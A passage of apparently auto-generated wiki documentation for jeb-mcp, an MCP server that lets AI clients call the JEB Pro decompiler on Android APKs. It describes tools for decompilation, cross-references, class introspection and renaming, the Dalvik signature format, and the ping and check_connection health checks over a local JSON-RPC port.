Lcom/example/app/MainActivity;
└────────┬─────────────────┘└┘
    Package Path         Semicolon terminator
```

**Parameters:**
- `filepath` (str): Absolute path to APK file
- `class_signature` (str): Fully-qualified class signature in Java internal format

**Returns:** `str` - Complete decompiled Java class source code, or `None` if class not found or decompilation fails

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:561-594]()  
**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:96-117]()

**Example Usage:**
```python
code = mcp.call_tool(
    "get_class_decompiled_code",
    "/path/to/app.apk",
    "Lcom/example/MainActivity;"
)
# Returns: "package com.example;\n\nimport android.app.Activity;\n...\npublic class MainActivity extends Activity {\n    ..."
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:561-594](), [jeb-mcp/src/jeb_mcp/server_generated.py:96-117]()

---

## Code Analysis and Navigation

### get_method_callers

**Signature:**
```python
@mcp.tool()
def get_method_callers(
    filepath: Annotated[str, "full apk file path."],
    method_signature: Annotated[str, "fully-qualified signature e.g. Lcom/abc/Foo;->bar(I[JLjava/Lang/String;)V"]
) -> list[(str, str)]
```

**Description:**  
Performs cross-reference analysis to find all locations that call the specified method. Uses JEB's `ActionXrefsData` to query the analysis database.

**Parameters:**
- `filepath` (str): Absolute path to APK file
- `method_signature` (str): Fully-qualified method signature

**Returns:** `list[tuple[str, str]]` - List of (address, details) tuples where:
  - `address`: Caller method signature
  - `details`: Additional context about the call site

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:597-627]()  
**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:120-134]()

**Cross-Reference Query Process:**

```mermaid
graph TB
    Method["IMethod<br/>from signature"]
    ActionXrefsData["ActionXrefsData<br/>(result container)"]
    ActionContext["ActionContext<br/>(QUERY_XREFS)"]
    PrepareExecution["codeUnit.prepareExecution()"]
    Results["Addresses + Details<br/>tuples"]
    
    Method -->|"getItemId()"| ActionContext
    ActionContext -->|"pass to"| PrepareExecution
    PrepareExecution -->|"populates"| ActionXrefsData
    ActionXrefsData -->|"extract"| Results
```

**Example Usage:**
```python
callers = mcp.call_tool(
    "get_method_callers",
    "/path/to/app.apk",
    "Lcom/example/Utils;->encrypt([B)[B"
)
# Returns: [
#   ("Lcom/example/MainActivity;->sendData(Ljava/lang/String;)V", "Call at offset +0x1A"),
#   ("Lcom/example/NetworkManager;->upload([B)Z", "Call at offset +0x2C"),
#   ...
# ]
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:597-627](), [jeb-mcp/src/jeb_mcp/server_generated.py:120-134]()

### get_method_overrides

**Signature:**
```python
@mcp.tool()
def get_method_overrides(
    filepath: Annotated[str, "full apk file path."],
    method_signature: Annotated[str, "fully-qualified signature e.g. Lcom/abc/Foo;->bar(I[JLjava/Lang/String;)V"]
) -> list[(str, str)]
```

**Description:**  
Finds all methods that override the specified method in subclasses. Useful for understanding polymorphism and virtual method dispatch.

**Parameters:**
- `filepath` (str): Absolute path to APK file
- `method_signature` (str): Fully-qualified method signature

**Returns:** `list[tuple[str, str]]` - List of (address, details) tuples for overriding methods

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:630-655]()  
**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:137-151]()

**Example Usage:**
```python
overrides = mcp.call_tool(
    "get_method_overrides",
    "/path/to/app.apk",
    "Lcom/example/BaseHandler;->handle(Ljava/lang/String;)V"
)
# Returns: [
#   ("Lcom/example/LoginHandler;->handle(Ljava/lang/String;)V", "Override in subclass"),
#   ("Lcom/example/DataHandler;->handle(Ljava/lang/String;)V", "Override in subclass"),
#   ...
# ]
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:630-655](), [jeb-mcp/src/jeb_mcp/server_generated.py:137-151]()

---

## Class Introspection

### get_superclass

**Signature:**
```python
@mcp.tool()
def get_superclass(
    filepath: Annotated[str, "full apk file path."],
    class_signature: Annotated[str, "fully-qualified signature e.g. Lcom/abc/Foo;"]
) -> str
```

**Description:**  
Retrieves the superclass (parent class) signature for the specified class.

**Parameters:**
- `filepath` (str): Absolute path to APK file
- `class_signature` (str): Fully-qualified class signature

**Returns:** `str` - Superclass signature, or `None` if class not found or has no superclass

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:658-672]()  
**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:154-165]()

**Example Usage:**
```python
superclass = mcp.call_tool(
    "get_superclass",
    "/path/to/app.apk",
    "Lcom/example/MainActivity;"
)
# Returns: "Landroid/app/Activity;"
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:658-672](), [jeb-mcp/src/jeb_mcp/server_generated.py:154-165]()

### get_interfaces

**Signature:**
```python
@mcp.tool()
def get_interfaces(
    filepath: Annotated[str, "full apk file path."],
    class_signature: Annotated[str, "fully-qualified signature e.g. Lcom/abc/Foo;"]
) -> list[str]
```

**Description:**  
Retrieves all interface signatures implemented by the specified class.

**Parameters:**
- `filepath` (str): Absolute path to APK file
- `class_signature` (str): Fully-qualified class signature

**Returns:** `list[str]` - List of interface signatures, or empty list if none

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:675-694]()  
**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:168-179]()

**Example Usage:**
```python
interfaces = mcp.call_tool(
    "get_interfaces",
    "/path/to/app.apk",
    "Lcom/example/NetworkManager;"
)
# Returns: ["Ljava/io/Closeable;", "Ljava/lang/Runnable;"]
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:675-694](), [jeb-mcp/src/jeb_mcp/server_generated.py:168-179]()

### get_class_methods

**Signature:**
```python
@mcp.tool()
def get_class_methods(
    filepath: Annotated[str, "full apk file path."],
    class_signature: Annotated[str, "fully-qualified signature e.g. Lcom/abc/Foo;"]
) -> list[str]
```

**Description:**  
Retrieves all method signatures defined in the specified class (excluding inherited methods).

**Parameters:**
- `filepath` (str): Absolute path to APK file
- `class_signature` (str): Fully-qualified class signature

**Returns:** `list[str]` - List of fully-qualified method signatures

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:697-717]()  
**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:182-193]()

**Example Usage:**
```python
methods = mcp.call_tool(
    "get_class_methods",
    "/path/to/app.apk",
    "Lcom/example/MainActivity;"
)
# Returns: [
#   "Lcom/example/MainActivity;->onCreate(Landroid/os/Bundle;)V",
#   "Lcom/example/MainActivity;->onResume()V",
#   "Lcom/example/MainActivity;->initViews()V",
#   ...
# ]
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:697-717](), [jeb-mcp/src/jeb_mcp/server_generated.py:182-193]()

### get_class_fields

**Signature:**
```python
@mcp.tool()
def get_class_fields(
    filepath: Annotated[str, "full apk file path."],
    class_signature: Annotated[str, "fully-qualified signature e.g. Lcom/abc/Foo;"]
) -> list[str]
```

**Description:**  
Retrieves all field signatures defined in the specified class (excluding inherited fields).

**Parameters:**
- `filepath` (str): Absolute path to APK file
- `class_signature` (str): Fully-qualified class signature

**Returns:** `list[str]` - List of fully-qualified field signatures

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:720-740]()  
**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:196-207]()

**Example Usage:**
```python
fields = mcp.call_tool(
    "get_class_fields",
    "/path/to/app.apk",
    "Lcom/example/MainActivity;"
)
# Returns: [
#   "Lcom/example/MainActivity;->mTextView:Landroid/widget/TextView;",
#   "Lcom/example/MainActivity;->mHandler:Landroid/os/Handler;",
#   "Lcom/example/MainActivity;->TAG:Ljava/lang/String;",
#   ...
# ]
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:720-740](), [jeb-mcp/src/jeb_mcp/server_generated.py:196-207]()

---

## Refactoring Operations

These methods modify the APK's metadata within JEB's analysis database. Changes are **not** saved to disk automatically.

### rename_class_name

**Signature:**
```python
@mcp.tool()
def rename_class_name(
    filepath: Annotated[str, "full apk file path"],
    class_signature: Annotated[str, "fully-qualified signature e.g. Lcom/abc/Foo;"],
    new_class_name: Annotated[str, "new name without package, e.g. 'MyNewClass'"]
) -> bool
```

**Description:**  
Renames a class within JEB's analysis database. The new name should be the simple class name only (no package prefix or type suffix).

**Parameters:**
- `filepath` (str): Absolute path to APK file
- `class_signature` (str): Fully-qualified class signature to rename
- `new_class_name` (str): New simple class name (e.g., `"MyNewClass"`, not `"Lcom/example/MyNewClass;"`)

**Returns:** `bool` - `True` if rename succeeded, `False` if class not found or operation failed

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:743-759]()  
**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:210-233]()

**Example Usage:**
```python
success = mcp.call_tool(
    "rename_class_name",
    "/path/to/app.apk",
    "Lcom/example/a;",
    "LoginManager"
)
# Returns: True
# Class is now known as "LoginManager" in JEB (displayed as Lcom/example/LoginManager;)
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:743-759](), [jeb-mcp/src/jeb_mcp/server_generated.py:210-233]()

### rename_method_name

**Signature:**
```python
@mcp.tool()
def rename_method_name(
    filepath: Annotated[str, "full apk file path"],
    class_signature: Annotated[str, "fully-qualified class signature e.g. Lcom/abc/Foo;"],
    method_signature: Annotated[str, "fully-qualified method signature e.g. Lcom/abc/Foo;->bar(I)V"],
    new_method_name: Annotated[str, "new name without parameters, e.g. 'myNewMethod'"]
) -> bool
```

**Description:**  
Renames a method within JEB's analysis database. The method is located by iterating through all methods in the class and comparing signatures.

**Parameters:**
- `filepath` (str): Absolute path to APK file
- `class_signature` (str): Fully-qualified class signature containing the method
- `method_signature` (str): Fully-qualified method signature to rename
- `new_method_name` (str): New simple method name (e.g., `"processData"`, not including parameters)

**Returns:** `bool` - `True` if rename succeeded, `False` if class or method not found

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:762-784]()  
**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:236-268]()

**Example Usage:**
```python
success = mcp.call_tool(
    "rename_method_name",
    "/path/to/app.apk",
    "Lcom/example/MainActivity;",
    "Lcom/example/MainActivity;->a(Ljava/lang/String;)V",
    "sendAnalytics"
)
# Returns: True
# Method now displayed as Lcom/example/MainActivity;->sendAnalytics(Ljava/lang/String;)V
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:762-784](), [jeb-mcp/src/jeb_mcp/server_generated.py:236-268]()

### rename_class_field

**Signature:**
```python
@mcp.tool()
def rename_class_field(
    filepath: Annotated[str, "full apk file path"],
    class_signature: Annotated[str, "fully-qualified class signature e.g. Lcom/abc/Foo;"],
    field_signature: Annotated[str, "fully-qualified field signature e.g. Lcom/abc/Foo;->flag1:Z"],
    new_field_name: Annotated[str, "new name without type, e.g. 'myNewField'"]
) -> bool
```

**Description:**  
Renames a field within JEB's analysis database. The field is located by iterating through all fields in the class and comparing signatures.

**Parameters:**
- `filepath` (str): Absolute path to APK file
- `class_signature` (str): Fully-qualified class signature containing the field
- `field_signature` (str): Fully-qualified field signature to rename
- `new_field_name` (str): New simple field name (e.g., `"isEnabled"`, not including type)

**Returns:** `bool` - `True` if rename succeeded, `False` if class or field not found

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:787-811]()  
**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:271-302]()

**Example Usage:**
```python
success = mcp.call_tool(
    "rename_class_field",
    "/path/to/app.apk",
    "Lcom/example/Config;",
    "Lcom/example/Config;->a:Z",
    "isDebugMode"
)
# Returns: True
# Field now displayed as Lcom/example/Config;->isDebugMode:Z
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:787-811](), [jeb-mcp/src/jeb_mcp/server_generated.py:271-302]()

---

## Signature Format Reference

Java-style internal addresses are used throughout the API to identify code entities. This format is standard in DEX/Dalvik bytecode analysis.

### Format Components

```mermaid
graph TB
    subgraph "Package Name"
        P1["Original: com.example.app"]
        P2["Internal: Lcom/example/app/"]
        P1 --> P2
    end
    
    subgraph "Class/Type Name"
        C1["Original: MainActivity"]
        C2["Internal: Lcom/example/app/MainActivity;"]
        C1 --> C2
    end
    
    subgraph "Method Signature"
        M1["Original: void onCreate(Bundle b)"]
        M2["Internal: Lcom/example/app/MainActivity;->onCreate(Landroid/os/Bundle;)V"]
        M1 --> M2
    end
    
    subgraph "Field Signature"
        F1["Original: boolean mFlag"]
        F2["Internal: Lcom/example/app/MainActivity;->mFlag:Z"]
        F1 --> F2
    end
```

### Type Encoding

| Java Type | Internal Encoding | Example |
|-----------|------------------|---------|
| `void` | `V` | Return type of `onCreate(Bundle)V` |
| `boolean` | `Z` | Field type in `mFlag:Z` |
| `byte` | `B` | Parameter in `write(B)V` |
| `char` | `C` | Parameter in `charAt(I)C` |
| `short` | `S` | Field in `mShort:S` |
| `int` | `I` | Parameter in `add(II)I` |
| `long` | `J` | Parameter in `sleep(J)V` |
| `float` | `F` | Field in `mFloat:F` |
| `double` | `D` | Parameter in `sqrt(D)D` |
| `ClassName` | `Lpackage/path/ClassName;` | `Ljava/lang/String;` |
| `ClassName[]` | `[Lpackage/path/ClassName;` | `[Ljava/lang/Object;` |
| `int[]` | `[I` | Parameter in `sort([I)V` |
| `int[][]` | `[[I` | Multi-dimensional array |

### Complete Examples

**Package:**
```
com.example.app  →  Lcom/example/app/
```

**Class:**
```
com.example.app.MainActivity  →  Lcom/example/app/MainActivity;
```

**Method with No Parameters:**
```
void onResume()  →  Lcom/example/app/MainActivity;->onResume()V
```

**Method with Primitive Parameters:**
```
int add(int x, int y)  →  Lcom/example/app/Calculator;->add(II)I
```

**Method with Object Parameters:**
```
void onCreate(Bundle savedInstanceState)  
→  Lcom/example/app/MainActivity;->onCreate(Landroid/os/Bundle;)V
```

**Method with Mixed Parameters:**
```
String format(int code, String template, Object[] args)
→  Lcom/example/app/Formatter;->format(ILjava/lang/String;[Ljava/lang/Object;)Ljava/lang/String;
```

**Field - Primitive Type:**
```
boolean mFlag  →  Lcom/example/app/Config;->mFlag:Z
```

**Field - Object Type:**
```
TextView mTextView  →  Lcom/example/app/MainActivity;->mTextView:Landroid/widget/TextView;
```

**Field - Array Type:**
```
String[] mItems  →  Lcom/example/app/ListManager;->mItems:[Ljava/lang/String;
```

### Common Pitfalls

| Incorrect | Correct | Note |
|-----------|---------|------|
| `com.example.MainActivity` | `Lcom/example/MainActivity;` | Missing `L` prefix and `;` suffix |
| `Lcom.example.MainActivity;` | `Lcom/example/MainActivity;` | Use `/` not `.` in path |
| `Lcom/example/MainActivity` | `Lcom/example/MainActivity;` | Missing `;` terminator |
| `MainActivity;->onCreate(Bundle)V` | `Lcom/example/MainActivity;->onCreate(Landroid/os/Bundle;)V` | Need fully qualified class and parameter types |
| `onCreate(Landroid/os/Bundle;)` | `Lcom/example/MainActivity;->onCreate(Landroid/os/Bundle;)V` | Missing class prefix and return type |

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:528-533](), [jeb-mcp/src/jeb_mcp/server_generated.py:80-86](), [jeb-mcp/src/jeb_mcp/server_generated.py:104-109]()

---

## API Method Summary Table

| Method | Category | Parameters | Return Type | Write Operation |
|--------|----------|------------|-------------|-----------------|
| `ping` | Connectivity | None | `str` | No |
| `get_manifest` | Manifest | `filepath` | `str` | No |
| `get_all_exported_activities` | Manifest | `filepath` | `list[str]` | No |
| `get_exported_activities_count` | Manifest | `filepath` | `int` | No |
| `get_an_exported_activity_by_index` | Manifest | `filepath`, `index` | `str` | No |
| `get_method_decompiled_code` | Decompilation | `filepath`, `method_signature` | `str` | No |
| `get_class_decompiled_code` | Decompilation | `filepath`, `class_signature` | `str` | No |
| `get_method_callers` | Navigation | `filepath`, `method_signature` | `list[tuple]` | No |
| `get_method_overrides` | Navigation | `filepath`, `method_signature` | `list[tuple]` | No |
| `get_superclass` | Introspection | `filepath`, `class_signature` | `str` | No |
| `get_interfaces` | Introspection | `filepath`, `class_signature` | `list[str]` | No |
| `get_class_methods` | Introspection | `filepath`, `class_signature` | `list[str]` | No |
| `get_class_fields` | Introspection | `filepath`, `class_signature` | `list[str]` | No |
| `rename_class_name` | Refactoring | `filepath`, `class_signature`, `new_class_name` | `bool` | **Yes** |
| `rename_method_name` | Refactoring | `filepath`, `class_signature`, `method_signature`, `new_method_name` | `bool` | **Yes** |
| `rename_class_field` | Refactoring | `filepath`, `class_signature`, `field_signature`, `new_field_name` | `bool` | **Yes** |

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:1-303](), [jeb-mcp/src/jeb_mcp/MCP.py:327-812]()

---

# Page: Connectivity and Health

# Connectivity and Health

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [jeb-mcp/src/jeb_mcp/server.py](jeb-mcp/src/jeb_mcp/server.py)
- [jeb-mcp/src/jeb_mcp/server_generated.py](jeb-mcp/src/jeb_mcp/server_generated.py)

</details>



This page documents the two methods used to verify that the jebmcp system is operational: `ping` and `check_connection`. These methods test the connection between the FastMCP server and the JEB Pro plugin's JSON-RPC server.

For information about configuring client connections, see [Client Configuration](#5). For troubleshooting connection failures, see [Connection Issues](#8.1).

## Overview

The jebmcp system provides two health check mechanisms that operate at different levels of the architecture:

| Method | Location | Purpose | Response Type |
|--------|----------|---------|---------------|
| `ping` | MCP tool | Simple JSON-RPC roundtrip test | Success string |
| `check_connection` | MCP tool | User-friendly connectivity check with error guidance | Status message |

Both methods verify that the JEB Pro plugin's JSON-RPC server is running and reachable at `localhost:16161`. They do not require an APK file to be loaded and perform no analysis operations.

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:8-11](), [jeb-mcp/src/jeb_mcp/server.py:57-68]()

## Architecture

### Connectivity Check Flow

```mermaid
sequenceDiagram
    participant Client as "MCP Client<br/>(RooCode/Cline)"
    participant MCP_Tool as "MCP Tool<br/>@mcp.tool"
    participant JSONRPC_Client as "make_jsonrpc_request"
    participant HTTP as "HTTP Connection<br/>localhost:16161"
    participant JEB_Server as "JEB Plugin<br/>JSON-RPC Server"
    
    Note over Client,JEB_Server: ping() Flow
    Client->>MCP_Tool: Call ping()
    MCP_Tool->>JSONRPC_Client: make_jsonrpc_request("ping")
    JSONRPC_Client->>HTTP: POST /mcp<br/>{"method": "ping"}
    HTTP->>JEB_Server: HTTP Request
    JEB_Server-->>HTTP: {"result": "pong"}
    HTTP-->>JSONRPC_Client: JSON Response
    JSONRPC_Client-->>MCP_Tool: "pong"
    MCP_Tool-->>Client: "pong"
    
    Note over Client,JEB_Server: check_connection() Flow
    Client->>MCP_Tool: Call check_connection()
    MCP_Tool->>JSONRPC_Client: make_jsonrpc_request("ping")
    JSONRPC_Client->>HTTP: POST /mcp<br/>{"method": "ping"}
    
    alt JEB Plugin Running
        HTTP->>JEB_Server: HTTP Request
        JEB_Server-->>HTTP: {"result": "pong"}
        HTTP-->>JSONRPC_Client: Success
        JSONRPC_Client-->>MCP_Tool: "pong"
        MCP_Tool-->>Client: "Successfully connected to JEB Pro"
    else Connection Failed
        HTTP-->>JSONRPC_Client: Connection Refused
        JSONRPC_Client-->>MCP_Tool: Exception
        MCP_Tool-->>Client: "Failed to connect! Did you run<br/>Edit -> Scripts -> MCP?"
    end
```

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:15-54](), [jeb-mcp/src/jeb_mcp/server.py:57-68](), [jeb-mcp/src/jeb_mcp/server_generated.py:8-11]()

### Component Responsibilities

```mermaid
graph TB
    subgraph FastMCP_Server["FastMCP Server (server.py)"]
        ping_tool["ping() MCP Tool"]
        check_conn_tool["check_connection() MCP Tool"]
        jsonrpc_client["make_jsonrpc_request()"]
    end
    
    subgraph Network["Network Layer"]
        http_conn["HTTPConnection<br/>localhost:16161"]
    end
    
    subgraph JEB_Plugin["JEB Plugin (MCP.py)"]
        rpc_server["JSON-RPC Server"]
        ping_handler["ping() Handler"]
    end
    
    ping_tool -->|"calls"| jsonrpc_client
    check_conn_tool -->|"calls"| jsonrpc_client
    jsonrpc_client -->|"POST /mcp"| http_conn
    http_conn -->|"dispatches"| rpc_server
    rpc_server -->|"routes to"| ping_handler
    
    ping_handler -.->|"returns 'pong'"| rpc_server
    rpc_server -.->|"JSON response"| http_conn
    http_conn -.->|"parses result"| jsonrpc_client
    jsonrpc_client -.->|"returns string"| ping_tool
    jsonrpc_client -.->|"returns/throws"| check_conn_tool
```

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:15-68](), [jeb-mcp/src/jeb_mcp/server_generated.py:8-11]()

## ping Method

### Function Signature

```python
@mcp.tool()
def ping() -> str:
    """Do a simple ping to check server is alive and running"""
```

### Implementation

The `ping` method is defined in [jeb-mcp/src/jeb_mcp/server_generated.py:8-11]() as an MCP tool. It performs a minimal JSON-RPC call to the JEB plugin's `ping` endpoint without any parameters.

```python
return make_jsonrpc_request("ping")
```

### Request Format

When `ping()` is called, the following JSON-RPC request is sent to `http://localhost:16161/mcp`:

```json
{
  "jsonrpc": "2.0",
  "method": "ping",
  "params": [],
  "id": 1
}
```

### Response Format

On success, the JEB plugin returns:

```json
{
  "jsonrpc": "2.0",
  "result": "pong",
  "id": 1
}
```

The MCP tool returns the string `"pong"` to the client.

### Behavior

| Condition | Result |
|-----------|--------|
| JEB plugin running | Returns `"pong"` |
| JEB plugin not running | Raises `Exception` with connection error |
| Network/port issue | Raises `Exception` with HTTP error |

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:8-11](), [jeb-mcp/src/jeb_mcp/server.py:15-54]()

## check_connection Method

### Function Signature

```python
@mcp.tool()
def check_connection() -> str:
    """Check if the JEB plugin is running"""
```

### Implementation

The `check_connection` method is defined in [jeb-mcp/src/jeb_mcp/server.py:57-68]() and provides a user-friendly wrapper around the `ping` JSON-RPC call with platform-specific error messages.

```python
try:
    metadata = make_jsonrpc_request("ping")
    return "Successfully connected to JEB Pro"
except Exception:
    if sys.platform == "darwin":
        shortcut = "Ctrl+Option+M"
    else:
        shortcut = "Ctrl+Alt+M"
    return f"Failed to connect to JEB Pro! Did you run Edit -> Scripts -> MCP ({shortcut}) to start the server?"
```

### Platform-Specific Shortcuts

The method detects the operating system and provides the appropriate keyboard shortcut in error messages:

| Platform | `sys.platform` | Shortcut |
|----------|----------------|----------|
| macOS | `darwin` | `Ctrl+Option+M` |
| Windows/Linux | Other | `Ctrl+Alt+M` |

### Response Behavior

```mermaid
graph TD
    Start["check_connection() called"]
    Call["make_jsonrpc_request('ping')"]
    Success["Return 'Successfully connected to JEB Pro'"]
    CheckPlatform{"sys.platform == 'darwin'?"}
    MacError["Return 'Failed to connect!<br/>Did you run Edit -> Scripts -> MCP<br/>(Ctrl+Option+M)?'"]
    OtherError["Return 'Failed to connect!<br/>Did you run Edit -> Scripts -> MCP<br/>(Ctrl+Alt+M)?'"]
    
    Start --> Call
    Call -->|Success| Success
    Call -->|Exception| CheckPlatform
    CheckPlatform -->|Yes| MacError
    CheckPlatform -->|No| OtherError
```

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:57-68]()

### Example Responses

**Success:**
```
Successfully connected to JEB Pro
```

**Failure (macOS):**
```
Failed to connect to JEB Pro! Did you run Edit -> Scripts -> MCP (Ctrl+Option+M) to start the server?
```

**Failure (Windows/Linux):**
```
Failed to connect to JEB Pro! Did you run Edit -> Scripts -> MCP (Ctrl+Alt+M) to start the server?
```

## JSON-RPC Connection Details

### Connection Parameters

Both methods use the `make_jsonrpc_request` function defined in [jeb-mcp/src/jeb_mcp/server.py:15-54]() to establish connections:

| Parameter | Value | Description |
|-----------|-------|-------------|
| Host | `localhost` | JEB plugin runs locally |
| Port | `16161` | Fixed port used by MCP.py plugin |
| Endpoint | `/mcp` | JSON-RPC endpoint path |
| Protocol | HTTP | Unencrypted HTTP (local only) |
| Transport | `http.client.HTTPConnection` | Standard library HTTP client |

### Request ID Management

Each JSON-RPC request includes a unique ID managed by the global `jsonrpc_request_id` counter in [jeb-mcp/src/jeb_mcp/server.py:12]():

```python
jsonrpc_request_id = 1

def make_jsonrpc_request(method: str, *params):
    global jsonrpc_request_id
    # ...
    request = {
        "jsonrpc": "2.0",
        "method": method,
        "params": list(params),
        "id": jsonrpc_request_id,
    }
    jsonrpc_request_id += 1
```

The counter increments with each request to ensure unique IDs for request/response matching.

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:12-25]()

### Connection Lifecycle

```mermaid
graph LR
    Create["HTTPConnection<br/>created"]
    Request["conn.request()<br/>POST /mcp"]
    Response["conn.getresponse()<br/>Read body"]
    Parse["json.loads()<br/>Parse result"]
    Close["conn.close()<br/>Always executed"]
    Return["Return result"]
    
    Create --> Request
    Request --> Response
    Response --> Parse
    Parse --> Close
    Close --> Return
    
    Response -.->|"Exception"| Close
    Parse -.->|"Exception"| Close
```

The connection is created fresh for each request and closed in a `finally` block to ensure cleanup even on errors [jeb-mcp/src/jeb_mcp/server.py:51-54]().

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:15-54]()

## Error Handling

### Exception Propagation

The `ping` method propagates exceptions directly from `make_jsonrpc_request`, while `check_connection` catches all exceptions and converts them to user-friendly messages.

### Common Connection Errors

| Error Condition | Cause | Exception Type |
|----------------|-------|----------------|
| Port not listening | JEB plugin not started | `ConnectionRefusedError` |
| JEB Pro closed | Plugin terminated | `ConnectionRefusedError` |
| Port conflict | Another service on 16161 | `ConnectionRefusedError` |
| Network issue | Firewall/routing problem | `OSError` |
| JEB returned error | Plugin-side exception | `Exception` with JSON-RPC error |

### JSON-RPC Error Format

When the JEB plugin encounters an error, it returns a JSON-RPC error object. The `make_jsonrpc_request` function formats these into readable exceptions [jeb-mcp/src/jeb_mcp/server.py:37-44]():

```python
if "error" in data:
    error = data["error"]
    code = error["code"]
    message = error["message"]
    pretty = f"JSON-RPC error {code}: {message}"
    if "data" in error:
        pretty += "\n" + error["data"]
    raise Exception(pretty)
```

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:37-44]()

## Use Cases

### Initial Setup Verification

After installing jebmcp, use `check_connection` to verify the complete setup:

1. JEB Pro is running
2. MCP.py plugin has been executed
3. JSON-RPC server started successfully
4. Port 16161 is accessible

### Health Monitoring

Use `ping` in automated workflows to check system availability before performing analysis operations. The simple "pong" response makes it suitable for scripts.

### Debugging Connection Issues

When other API calls fail, use `check_connection` first to determine if the issue is:
- JEB plugin not running (connection refused)
- JEB plugin running but API call failed (successful ping, failed operation)

### Client Configuration Validation

MCP clients can call `check_connection` on startup to validate their configuration points to a working jebmcp instance before presenting the interface to users.

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:57-68](), [jeb-mcp/src/jeb_mcp/server_generated.py:8-11]()

## Comparison: ping vs check_connection

```mermaid
graph TB
    subgraph "ping()"
        P1["Minimal overhead"]
        P2["Direct error propagation"]
        P3["Returns 'pong'"]
        P4["Suitable for automation"]
    end
    
    subgraph "check_connection()"
        C1["User-friendly messages"]
        C2["Platform-specific guidance"]
        C3["Never throws exceptions"]
        C4["Suitable for interactive use"]
    end
    
    Both["Both test same endpoint:<br/>JEB plugin's ping handler"]
    
    P1 --> Both
    P2 --> Both
    P3 --> Both
    P4 --> Both
    
    C1 --> Both
    C2 --> Both
    C3 --> Both
    C4 --> Both
```

### Recommendation Matrix

| Scenario | Recommended Method | Reason |
|----------|-------------------|--------|
| Automated scripts | `ping` | Simple boolean check (success/exception) |
| User-facing tools | `check_connection` | Helpful error messages with remediation steps |
| Pre-flight checks | `check_connection` | Provides actionable feedback |
| Health monitoring | `ping` | Minimal overhead, clear success indicator |
| CI/CD pipelines | `ping` | Exception-based flow control |
| First-time setup | `check_connection` | Platform-specific keyboard shortcuts |

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:57-68](), [jeb-mcp/src/jeb_mcp/server_generated.py:8-11]()

## Integration with Other Tools

### Relationship to Other API Methods

All 16 MCP tools in [jeb-mcp/src/jeb_mcp/server_generated.py]() use the same `make_jsonrpc_request` function. The connectivity checks are unique in that they:

- Require no parameters (empty `params` array)
- Do not require an APK file to be loaded
- Execute instantly with no JEB Core API calls
- Serve as prerequisites for all other operations

For documentation of other API methods, see:
- [Manifest and Activity Analysis](#4.2)
- [Code Decompilation](#4.3)
- [Code Analysis and Navigation](#4.4)
- [Class Introspection](#4.5)
- [Refactoring Operations](#4.6)

### Client Configuration

The connectivity methods are typically included in `autoApprove` or `alwaysAllow` lists in client configurations since they are read-only and non-destructive. See [Permission Model](#5.4) for details.

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:1-303](), [jeb-mcp/src/jeb_mcp/server.py:15-54]()

---

# Page: Manifest and Activity Analysis

# Manifest and Activity Analysis

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [jeb-mcp/src/jeb_mcp/MCP.py](jeb-mcp/src/jeb_mcp/MCP.py)
- [jeb-mcp/src/jeb_mcp/server_generated.py](jeb-mcp/src/jeb_mcp/server_generated.py)

</details>



This page documents the API methods for retrieving Android manifest data and analyzing exported Activity components from APK files. These methods provide access to the AndroidManifest.xml content and enable discovery of application entry points.

For code decompilation of discovered activities, see [Code Decompilation](#4.3). For general connectivity testing, see [Connectivity and Health](#4.1). For signature format requirements used in other APIs, see [Signature Format Reference](#4.7).

---

## Overview

The manifest and activity analysis methods provide three core capabilities:

1. **Manifest Retrieval**: Extract the complete AndroidManifest.xml content as formatted text
2. **Exported Activity Discovery**: Identify all Activities that can be launched externally
3. **Activity Enumeration**: Access discovered activities by index for batch processing

All methods require an absolute file path to the target APK and automatically handle APK loading through the artifact management system (see [APK Artifact Management](#2.3)).

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:406-522]()

---

## Method Reference

### get_manifest

Retrieves the formatted text content of the AndroidManifest.xml file from an APK.

**Signature:**
```python
def get_manifest(filepath: str) -> str
```
